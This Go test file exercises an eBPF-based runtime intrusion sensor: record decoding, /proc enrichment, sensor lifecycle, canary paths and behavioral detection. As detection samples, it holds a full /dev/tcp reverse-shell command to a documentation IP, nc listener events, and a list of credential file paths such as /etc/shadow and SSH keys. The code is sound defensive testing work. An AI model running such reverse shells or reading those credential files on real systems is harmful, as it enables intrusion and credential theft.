package ebpf

import (
	"context"
	"encoding/binary"
	"net/netip"
	"os"
	"path/filepath"
	"runtime"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/lilfrogdev/vulnfrog/internal/models"
)

func BenchmarkEvaluateEvent(b *testing.B) {
	for name, sample := range map[string]models.RuntimeEvent{
		"benign_exec":   {Kind: models.RuntimeKindExec, Comm: "ls", Exe: "/usr/bin/ls", Args: "ls -la"},
		"reverse_shell": {Kind: models.RuntimeKindExec, Comm: "bash", Args: "bash -i"},
		"file_open":     {Kind: models.RuntimeKindFileOpen, Comm: "cat", FilePath: "/etc/shadow"},
	} {
		b.Run(name, func(b *testing.B) {
			for b.Loop() {
				evt := sample
				EvaluateEvent(&evt)
			}
		})
	}
}

func BenchmarkBehavioralIngest(b *testing.B) {
	e := NewBehavioralEngine()
	var worker atomic.Uint64
	now := time.Now()
	evt := models.RuntimeEvent{Kind: models.RuntimeKindExec, Comm: "whoami"}
	b.RunParallel(func(pb *testing.PB) {
		host := "host-" + strconv.FormatUint(worker.Add(1)%8, 10)
		for pb.Next() {
			e.ObserveRuntime(host, evt, nil, nil, now)
		}
	})
}

func TestEncodeRingRecordLayout(t *testing.T) {
	rec := RingRecord{
		EventType:  RingEventNetConnect,
		Flags:      7,
		PID:        4242,
		PPID:       1,
		UID:        1000,
		DestPort:   4444,
		AddrFamily: AFInet,
	}
	rec.Comm[0] = 'b'
	rec.Aux[0] = 'x'
	raw := EncodeRingRecord(rec)
	if len(raw) != RingRecordSize {
		t.Fatalf("encoded length = %d, want %d", len(raw), RingRecordSize)
	}
	if got := binary.LittleEndian.Uint32(raw[0:4]); got != RingEventNetConnect {
		t.Errorf("EventType at 0 = %d", got)
	}
	if got := binary.LittleEndian.Uint32(raw[4:8]); got != 7 {
		t.Errorf("Flags at 4 = %d", got)
	}
	if got := binary.LittleEndian.Uint32(raw[8:12]); got != 4242 {
		t.Errorf("PID at 8 = %d", got)
	}
	if got := binary.LittleEndian.Uint32(raw[12:16]); got != 1 {
		t.Errorf("PPID at 12 = %d", got)
	}
	if got := binary.LittleEndian.Uint32(raw[16:20]); got != 1000 {
		t.Errorf("UID at 16 = %d", got)
	}
	if got := binary.LittleEndian.Uint16(raw[20:22]); got != 4444 {
		t.Errorf("DestPort at 20 = %d", got)
	}
	if got := binary.LittleEndian.Uint16(raw[22:24]); got != AFInet {
		t.Errorf("AddrFamily at 22 = %d", got)
	}
	if raw[40] != 'b' || raw[56] != 'x' {
		t.Errorf("comm/aux offsets wrong: comm=%q aux=%q", raw[40], raw[56])
	}
}

func TestDecodeRingRecordExec(t *testing.T) {
	rec := RingRecord{EventType: RingEventExec, PID: 4242, PPID: 1, UID: 0}
	copy(rec.Comm[:], "bash")
	copy(rec.Aux[:], "bash -i")
	evt, err := DecodeRingRecord(EncodeRingRecord(rec))
	if err != nil {
		t.Fatal(err)
	}
	if evt.Kind != models.RuntimeKindExec {
		t.Errorf("Kind = %q", evt.Kind)
	}
	if evt.PID != 4242 || evt.PPID != 1 || evt.UID != 0 {
		t.Errorf("ids not preserved: %+v", evt)
	}
	if evt.Comm != "bash" {
		t.Errorf("Comm = %q", evt.Comm)
	}
	if evt.Args != "bash -i" {
		t.Errorf("Args = %q", evt.Args)
	}
	if evt.FilePath != "" || evt.DestIP != "" || evt.DestPort != 0 {
		t.Errorf("unexpected network/file data: %+v", evt)
	}
	if evt.Severity != models.SeverityInfo {
		t.Errorf("Severity = %q", evt.Severity)
	}
	if evt.SensorMode != models.RuntimeModeCoreEBPF {
		t.Errorf("SensorMode = %q", evt.SensorMode)
	}
	if evt.Timestamp.IsZero() {
		t.Error("Timestamp not set")
	}
}

func TestDecodeRingRecordIPv4Connect(t *testing.T) {
	rec := RingRecord{
		EventType:  RingEventNetConnect,
		PID:        100,
		DestPort:   4444,
		AddrFamily: AFInet,
		DestIP:     [16]byte{185, 220, 101, 47},
	}
	copy(rec.Comm[:], "postgres")
	evt, err := DecodeRingRecord(EncodeRingRecord(rec))
	if err != nil {
		t.Fatal(err)
	}
	if evt.Kind != models.RuntimeKindNetConnect {
		t.Errorf("Kind = %q", evt.Kind)
	}
	if evt.DestIP != "185.220.101.47" {
		t.Errorf("DestIP = %q", evt.DestIP)
	}
	if evt.DestPort != 4444 {
		t.Errorf("DestPort = %d", evt.DestPort)
	}
	if evt.Comm != "postgres" {
		t.Errorf("Comm = %q", evt.Comm)
	}
}

func TestDecodeRingRecordIPv6Connect(t *testing.T) {
	addr := netip.MustParseAddr("2606:4700:4700::1111").As16()
	rec := RingRecord{
		EventType:  RingEventNetConnect,
		DestPort:   443,
		AddrFamily: AFInet6,
		DestIP:     addr,
	}
	evt, err := DecodeRingRecord(EncodeRingRecord(rec))
	if err != nil {
		t.Fatal(err)
	}
	if evt.DestIP != "2606:4700:4700::1111" {
		t.Errorf("DestIP = %q", evt.DestIP)
	}
	if evt.DestPort != 443 {
		t.Errorf("DestPort = %d", evt.DestPort)
	}
}

func TestDecodeRingRecordNetBindIPv4(t *testing.T) {
	rec := RingRecord{
		EventType:  RingEventNetBind,
		PID:        200,
		DestPort:   4444,
		AddrFamily: AFInet,
		DestIP:     [16]byte{10, 0, 0, 5},
	}
	copy(rec.Comm[:], "nc")
	evt, err := DecodeRingRecord(EncodeRingRecord(rec))
	if err != nil {
		t.Fatal(err)
	}
	if evt.Kind != models.RuntimeKindNetBind {
		t.Errorf("Kind = %q", evt.Kind)
	}
	if evt.DestIP != "10.0.0.5" {
		t.Errorf("DestIP = %q", evt.DestIP)
	}
	if evt.DestPort != 4444 {
		t.Errorf("DestPort = %d", evt.DestPort)
	}
	if evt.Comm != "nc" {
		t.Errorf("Comm = %q", evt.Comm)
	}
}

func TestDecodeRingRecordNetBindIPv6(t *testing.T) {
	addr := netip.MustParseAddr("2001:db8::2").As16()
	rec := RingRecord{
		EventType:  RingEventNetBind,
		DestPort:   8080,
		AddrFamily: AFInet6,
		DestIP:     addr,
	}
	copy(rec.Comm[:], "python3")
	evt, err := DecodeRingRecord(EncodeRingRecord(rec))
	if err != nil {
		t.Fatal(err)
	}
	if evt.Kind != models.RuntimeKindNetBind {
		t.Errorf("Kind = %q", evt.Kind)
	}
	if evt.DestIP != "2001:db8::2" {
		t.Errorf("DestIP = %q", evt.DestIP)
	}
	if evt.DestPort != 8080 {
		t.Errorf("DestPort = %d", evt.DestPort)
	}
}

func TestDecodeRingRecordFileOpen(t *testing.T) {
	rec := RingRecord{EventType: RingEventFileOpen, PID: 7}
	copy(rec.Comm[:], "cat")
	copy(rec.Aux[:], "/etc/shadow")
	evt, err := DecodeRingRecord(EncodeRingRecord(rec))
	if err != nil {
		t.Fatal(err)
	}
	if evt.Kind != models.RuntimeKindFileOpen {
		t.Errorf("Kind = %q", evt.Kind)
	}
	if evt.FilePath != "/etc/shadow" {
		t.Errorf("FilePath = %q", evt.FilePath)
	}
	if evt.Args != "" {
		t.Errorf("Args = %q", evt.Args)
	}
}

func TestDecodeRingRecordPrivEsc(t *testing.T) {
	rec := RingRecord{EventType: RingEventPrivEsc, PID: 8, UID: 0}
	copy(rec.Comm[:], "bash")
	evt, err := DecodeRingRecord(EncodeRingRecord(rec))
	if err != nil {
		t.Fatal(err)
	}
	if evt.Kind != models.RuntimeKindPrivEsc {
		t.Errorf("Kind = %q", evt.Kind)
	}
	if evt.UID != 0 {
		t.Errorf("UID = %d", evt.UID)
	}
}

func TestDecodeRingRecordErrors(t *testing.T) {
	if _, err := DecodeRingRecord(make([]byte, RingRecordSize-1)); err == nil {
		t.Error("expected error for truncated record")
	}
	for _, eventType := range []uint32{0, 99} {
		raw := make([]byte, RingRecordSize)
		binary.LittleEndian.PutUint32(raw[0:4], eventType)
		if _, err := DecodeRingRecord(raw); err == nil {
			t.Errorf("expected error for event type %d", eventType)
		}
	}
}

func TestDecodeRingRecordTrimsNUL(t *testing.T) {
	rec := RingRecord{EventType: RingEventExec}
	copy(rec.Comm[:], "bash\x00garbage")
	copy(rec.Aux[:], "evil\x00tail")
	evt, err := DecodeRingRecord(EncodeRingRecord(rec))
	if err != nil {
		t.Fatal(err)
	}
	if evt.Comm != "bash" {
		t.Errorf("Comm = %q", evt.Comm)
	}
	if evt.Args != "evil" {
		t.Errorf("Args = %q", evt.Args)
	}
}

func TestEnrichFromProc(t *testing.T) {
	procRoot := t.TempDir()
	pid := uint32(4242)
	dir := filepath.Join(procRoot, "4242")
	if err := os.MkdirAll(dir, 0o755); err != nil {
		t.Fatal(err)
	}
	writeTestFile(t, filepath.Join(dir, "cmdline"), "evil\x00--flag\x00")
	if err := os.Symlink("/usr/bin/evil", filepath.Join(dir, "exe")); err != nil {
		t.Fatal(err)
	}
	writeTestFile(t, filepath.Join(dir, "status"), "Name:\tevil\nState:\tS (sleeping)\nPPid:\t1234\nUid:\t1000\n")
	hexID := strings.Repeat("ab12cd34", 8)
	writeTestFile(t, filepath.Join(dir, "cgroup"), "0::/system.slice/docker-"+hexID+".scope\n")

	evt := models.RuntimeEvent{PID: pid}
	EnrichFromProc(procRoot, &evt)
	if evt.Args != "evil --flag" {
		t.Errorf("Args = %q", evt.Args)
	}
	if evt.Exe != "/usr/bin/evil" {
		t.Errorf("Exe = %q", evt.Exe)
	}
	if evt.PPID != 1234 {
		t.Errorf("PPID = %d", evt.PPID)
	}
	if evt.ContainerID != "ab12cd34ab12" {
		t.Errorf("ContainerID = %q", evt.ContainerID)
	}
}

func TestEnrichFromProcPreservesExisting(t *testing.T) {
	procRoot := t.TempDir()
	dir := filepath.Join(procRoot, "55")
	if err := os.MkdirAll(dir, 0o755); err != nil {
		t.Fatal(err)
	}
	writeTestFile(t, filepath.Join(dir, "cmdline"), "from-proc")
	writeTestFile(t, filepath.Join(dir, "status"), "PPid:\t99\n")
	writeTestFile(t, filepath.Join(dir, "cgroup"), "0::/docker/"+strings.Repeat("dead", 16)+"\n")

	evt := models.RuntimeEvent{PID: 55, Args: "original", Exe: "/orig", PPID: 9, ContainerID: "keep"}
	EnrichFromProc(procRoot, &evt)
	if evt.Args != "original" || evt.Exe != "/orig" || evt.PPID != 9 || evt.ContainerID != "keep" {
		t.Errorf("existing values overwritten: %+v", evt)
	}
}

func TestEnrichFromProcStripsDeletedAndPreservesMemfd(t *testing.T) {
	cases := []struct{ target, want string }{
		{"/usr/sbin/sshd (deleted)", "/usr/sbin/sshd"},
		{"/memfd:evil (deleted)", "/memfd:evil (deleted)"},
	}
	for _, tc := range cases {
		procRoot := t.TempDir()
		dir := filepath.Join(procRoot, "70")
		if err := os.MkdirAll(dir, 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.Symlink(tc.target, filepath.Join(dir, "exe")); err != nil {
			t.Fatal(err)
		}
		evt := models.RuntimeEvent{PID: 70}
		EnrichFromProc(procRoot, &evt)
		if evt.Exe != tc.want {
			t.Errorf("Exe = %q, want %q", evt.Exe, tc.want)
		}
	}
}

func TestEnrichFromProcSkipsPodUIDWithoutContainer(t *testing.T) {
	procRoot := t.TempDir()
	dir := filepath.Join(procRoot, "71")
	if err := os.MkdirAll(dir, 0o755); err != nil {
		t.Fatal(err)
	}
	writeTestFile(t, filepath.Join(dir, "cgroup"), "0::/kubepods/burstable/pod0f1e2d3c\n")
	evt := models.RuntimeEvent{PID: 71}
	EnrichFromProc(procRoot, &evt)
	if evt.ContainerID != "" {
		t.Errorf("ContainerID = %q, want empty for pod UID without container", evt.ContainerID)
	}
}

func TestEnrichFromProcCapsCmdline(t *testing.T) {
	procRoot := t.TempDir()
	dir := filepath.Join(procRoot, "72")
	if err := os.MkdirAll(dir, 0o755); err != nil {
		t.Fatal(err)
	}
	writeTestFile(t, filepath.Join(dir, "cmdline"), strings.Repeat("a", 4096))
	evt := models.RuntimeEvent{PID: 72}
	EnrichFromProc(procRoot, &evt)
	if len(evt.Args) > 2048 {
		t.Errorf("Args length = %d, want <= 2048", len(evt.Args))
	}
}

func TestEnrichFromProcContainerVariants(t *testing.T) {
	hexID := strings.Repeat("0123456789ab", 5) + "0123"
	want := hexID[:12]
	tests := []struct {
		name   string
		cgroup string
	}{
		{"docker scope", "0::/system.slice/docker-" + hexID + ".scope"},
		{"docker nested", "0::/system.slice/docker-" + hexID + ".scope/init.scope"},
		{"docker dir", "0::/docker/" + hexID},
		{"containerd scope", "0::/system.slice/cri-containerd-" + hexID + ".scope"},
		{"containerd dir", "0::/containerd/" + hexID},
		{"libpod", "0::/machine.slice/libpod-" + hexID + ".scope"},
		{"crio", "0::/system.slice/crio-" + hexID + ".scope"},
		{"kubepods", "0::/kubepods/burstable/pod1234/" + hexID},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			procRoot := t.TempDir()
			dir := filepath.Join(procRoot, "10")
			if err := os.MkdirAll(dir, 0o755); err != nil {
				t.Fatal(err)
			}
			writeTestFile(t, filepath.Join(dir, "cgroup"), tt.cgroup)
			evt := models.RuntimeEvent{PID: 10}
			EnrichFromProc(procRoot, &evt)
			if evt.ContainerID != want {
				t.Errorf("ContainerID = %q, want %q", evt.ContainerID, want)
			}
		})
	}
}

func TestEnrichFromProcNoop(t *testing.T) {
	EnrichFromProc("", nil)
	empty := models.RuntimeEvent{}
	EnrichFromProc("", &empty)
	if empty.Args != "" || empty.Exe != "" || empty.PPID != 0 || empty.ContainerID != "" {
		t.Errorf("zero-pid event was enriched: %+v", empty)
	}
}

func writeTestFile(t *testing.T, path, content string) {
	t.Helper()
	if err := os.WriteFile(path, []byte(content), 0o644); err != nil {
		t.Fatal(err)
	}
}

func TestSensorDisabledLifecycle(t *testing.T) {
	s := NewSensor(SensorOptions{})
	if s.opts.MaxBuffer != DefaultMaxBufferedEvents {
		t.Errorf("MaxBuffer = %d", s.opts.MaxBuffer)
	}
	if s.opts.ProcRoot != "/proc" {
		t.Errorf("ProcRoot = %q", s.opts.ProcRoot)
	}
	if err := s.Start(context.Background()); err != nil {
		t.Fatalf("Start() = %v", err)
	}
	if err := s.Start(context.Background()); err != nil {
		t.Fatalf("second Start() = %v", err)
	}
	st := s.Status()
	if st.Mode != models.RuntimeModeDisabled || st.Enabled || st.Active {
		t.Errorf("disabled status = %+v", st)
	}
	if st.ProbesAttached == nil {
		t.Error("ProbesAttached must be non-nil")
	}
	if err := s.Stop(); err != nil {
		t.Fatalf("Stop() = %v", err)
	}
	if err := s.Stop(); err != nil {
		t.Fatalf("second Stop() = %v", err)
	}
}

func TestSensorEnabledLifecycle(t *testing.T) {
	s := NewSensor(SensorOptions{Enabled: true})
	if err := s.Start(context.Background()); err != nil {
		t.Fatalf("Start() = %v", err)
	}
	st := s.Status()
	if st.Enabled != true {
		t.Errorf("Enabled = %v", st.Enabled)
	}
	if runtime.GOOS != "linux" {
		if st.Mode != models.RuntimeModeUnsupportedOS {
			t.Errorf("Mode = %q, want unsupported_os", st.Mode)
		}
		if st.Active {
			t.Error("sensor must not be active on non-Linux")
		}
		if st.Reason == "" {
			t.Error("Reason must explain non-Linux fallback")
		}
	} else {
		switch st.Mode {
		case models.RuntimeModeCoreEBPF:
			if !st.Active {
				t.Error("core_ebpf sensor must be active")
			}
		case models.RuntimeModeUnavailable:
			if st.Active {
				t.Error("unavailable sensor must not be active")
			}
			if st.Reason == "" {
				t.Error("unavailable sensor must provide a reason")
			}
		default:
			t.Errorf("unexpected Linux mode %q", st.Mode)
		}
	}
	if err := s.Stop(); err != nil {
		t.Fatalf("Stop() = %v", err)
	}
	if s.Status().Active {
		t.Error("sensor active after Stop")
	}
}

func TestSensorConcurrentStartStop(t *testing.T) {
	s := NewSensor(SensorOptions{MaxBuffer: 8})
	ctx := context.Background()
	var wg sync.WaitGroup
	for i := 0; i < 16; i++ {
		wg.Add(2)
		go func() {
			defer wg.Done()
			_ = s.Start(ctx)
		}()
		go func() {
			defer wg.Done()
			_ = s.Stop()
		}()
	}
	wg.Wait()
	if err := s.Stop(); err != nil {
		t.Fatalf("Stop() = %v", err)
	}
	if s.Status().Active {
		t.Error("sensor active after concurrent Start/Stop")
	}
}

func TestSensorStartAfterStopIsNoop(t *testing.T) {
	s := NewSensor(SensorOptions{Enabled: true})
	if err := s.Start(context.Background()); err != nil {
		t.Fatalf("Start() = %v", err)
	}
	if err := s.Stop(); err != nil {
		t.Fatalf("Stop() = %v", err)
	}
	if err := s.Start(context.Background()); err != nil {
		t.Fatalf("Start() after Stop() = %v", err)
	}
	if s.Status().Active {
		t.Error("sensor restarted after Stop")
	}
}

func TestSensorBoundedBuffer(t *testing.T) {
	s := NewSensor(SensorOptions{MaxBuffer: 2})
	for i := 0; i < 3; i++ {
		s.Enqueue(models.RuntimeEvent{PID: uint32(i + 1)})
	}
	if got := s.Status().EventsDropped; got != 1 {
		t.Errorf("EventsDropped = %d, want 1", got)
	}
	events := s.DrainEvents()
	if len(events) != 2 {
		t.Fatalf("drained %d events, want 2", len(events))
	}
	if events[0].PID != 1 || events[1].PID != 2 {
		t.Errorf("unexpected buffered events: %+v", events)
	}
	if got := s.DrainEvents(); len(got) != 0 {
		t.Errorf("second drain returned %d events", len(got))
	}
}

func TestSensorDefaultBufferLimit(t *testing.T) {
	s := NewSensor(SensorOptions{})
	for i := 0; i < DefaultMaxBufferedEvents+5; i++ {
		s.Enqueue(models.RuntimeEvent{PID: uint32(i + 1)})
	}
	if got := s.Status().EventsDropped; got != 5 {
		t.Errorf("EventsDropped = %d, want 5", got)
	}
	if got := len(s.DrainEvents()); got != DefaultMaxBufferedEvents {
		t.Errorf("buffered %d events, want %d", got, DefaultMaxBufferedEvents)
	}
}

func TestSensorStatusCopy(t *testing.T) {
	s := NewSensor(SensorOptions{})
	st := s.Status()
	st.ProbesAttached = append(st.ProbesAttached, "mutated")
	if got := s.Status().ProbesAttached; len(got) != 0 {
		t.Errorf("Status returned shared slice: %v", got)
	}
}

func TestSensorDeliveryDroppedSeparateFromCaptureDropped(t *testing.T) {
	s := NewSensor(SensorOptions{MaxBuffer: 1})
	s.Enqueue(models.RuntimeEvent{PID: 1})
	s.Enqueue(models.RuntimeEvent{PID: 2})
	s.RecordDeliveryDropped(3)
	s.RecordDeliveryDropped(0)
	s.RecordDeliveryDropped(-2)

	st := s.Status()
	if st.EventsDropped != 1 {
		t.Fatalf("EventsDropped = %d, want 1", st.EventsDropped)
	}
	if st.DeliveryDropped != 3 {
		t.Fatalf("DeliveryDropped = %d, want 3", st.DeliveryDropped)
	}
}

func TestOpenatAllowedPrefixesCoversDetectorPathsAndCustomCanaries(t *testing.T) {
	base := openatAllowedPrefixes(nil)
	required := []string{
		"/etc/shadow",
		"/etc/gshadow",
		"/etc/security/opasswd",
		"/root/.ssh/id_rsa",
		"/home/alice/.ssh/id_ed25519",
		"/var/run/docker.sock",
		"/run/docker.sock",
		"/run/containerd/containerd.sock",
		"/tmp/payload",
		"/dev/shm/drop",
		"/memfd:elf",
	}
	for _, p := range required {
		matched := false
		for _, prefix := range base {
			if strings.HasPrefix(p, prefix) {
				matched = true
				break
			}
		}
		if !matched {
			t.Fatalf("detector path %q not covered by openatAllowedPrefixes: %v", p, base)
		}
	}

	custom := openatAllowedPrefixes([]string{"/opt/traps/honeypot.txt"})
	foundCustom := false
	for _, prefix := range custom {
		if strings.HasPrefix("/opt/traps/honeypot.txt", prefix) {
			foundCustom = true
			break
		}
	}
	if !foundCustom {
		t.Fatalf("custom canary prefix missing from %v", custom)
	}

	many := make([]string, 0, 20)
	for i := 0; i < 20; i++ {
		many = append(many, "/srv/custom-"+strconv.Itoa(i)+"/trap")
	}
	if fallback := openatAllowedPrefixes(many); len(fallback) != 1 || fallback[0] != "/" {
		t.Fatalf(">16 custom canaries must fall back to [\"/\"], got %v", fallback)
	}
}

func TestEvaluateEventCanaryAndEventToLogEventRedaction(t *testing.T) {
	evt := models.RuntimeEvent{
		Kind:     models.RuntimeKindExec,
		Comm:     "bash",
		Exe:      "/usr/bin/bash",
		Args:     "bash -i >& /dev/tcp/198.51.100.10/4444 0>&1 --token=vfk_supersecret1234567890",
		HostID:   "h1",
		Hostname: "web-1",
	}
	match, ok := EvaluateEvent(&evt)
	if !ok || match.RuleID != RuleReverseShell {
		t.Fatalf("EvaluateEvent reverse shell = (%+v, %v), want %s", match, ok, RuleReverseShell)
	}
	logEvt := EventToLogEvent(evt)
	if strings.Contains(logEvt.Message, "vfk_supersecret") || strings.Contains(logEvt.Fields["args"], "vfk_supersecret") {
		t.Fatalf("EventToLogEvent leaked secret: msg=%q args=%q", logEvt.Message, logEvt.Fields["args"])
	}

	canaryEvt := models.RuntimeEvent{Kind: models.RuntimeKindFileOpen, Comm: "cat", FilePath: "/opt/./traps/secret"}
	if _, canary, matched := EvaluateCanaryAccess(&canaryEvt, []string{"/opt/traps"}); !matched || canary != "/opt/traps" {
		t.Fatalf("EvaluateCanaryAccess non-canonical = (%q, %v), want /opt/traps", canary, matched)
	}
}

func TestBehavioralEngineRingWraparoundAndConcurrentShards(t *testing.T) {
	e := NewBehavioralEngine()
	base := time.Date(2026, 4, 10, 12, 0, 0, 0, time.UTC)

	// Push 600 recon events into one host to verify circular ring growth and wraparound beyond 512.
	for i := 0; i < 600; i++ {
		e.ObserveRuntime("h_ring", models.RuntimeEvent{
			Kind:      models.RuntimeKindExec,
			UID:       1000,
			Comm:      "whoami",
			Timestamp: base.Add(time.Duration(i) * time.Millisecond),
		}, nil, nil, base.Add(time.Duration(i)*time.Millisecond))
	}
	e.mu.RLock()
	h := e.hosts["h_ring"]
	e.mu.RUnlock()
	if h == nil {
		t.Fatal("h_ring missing from BehavioralEngine")
	}
	h.mu.Lock()
	count, capLen := h.count, len(h.events)
	h.mu.Unlock()
	if count != maxEventsPerHost || capLen != maxEventsPerHost {
		t.Fatalf("ring count=%d len=%d, want %d", count, capLen, maxEventsPerHost)
	}

	// Hammer 16 hosts across 8 concurrent goroutines including sweep ticks under -race.
	var wg sync.WaitGroup
	for g := 0; g < 8; g++ {
		wg.Add(1)
		go func(worker int) {
			defer wg.Done()
			for i := 0; i < 80; i++ {
				ts := base.Add(time.Duration(i) * 50 * time.Millisecond)
				host := "shard-" + strconv.Itoa((worker+i)%16)
				e.ObserveRuntime(host, models.RuntimeEvent{
					Kind:      models.RuntimeKindExec,
					UID:       uint32(1000 + worker),
					Comm:      "curl",
					Args:      "curl https://example.invalid",
					Timestamp: ts,
				}, nil, nil, ts)
			}
		}(g)
	}
	wg.Wait()
}
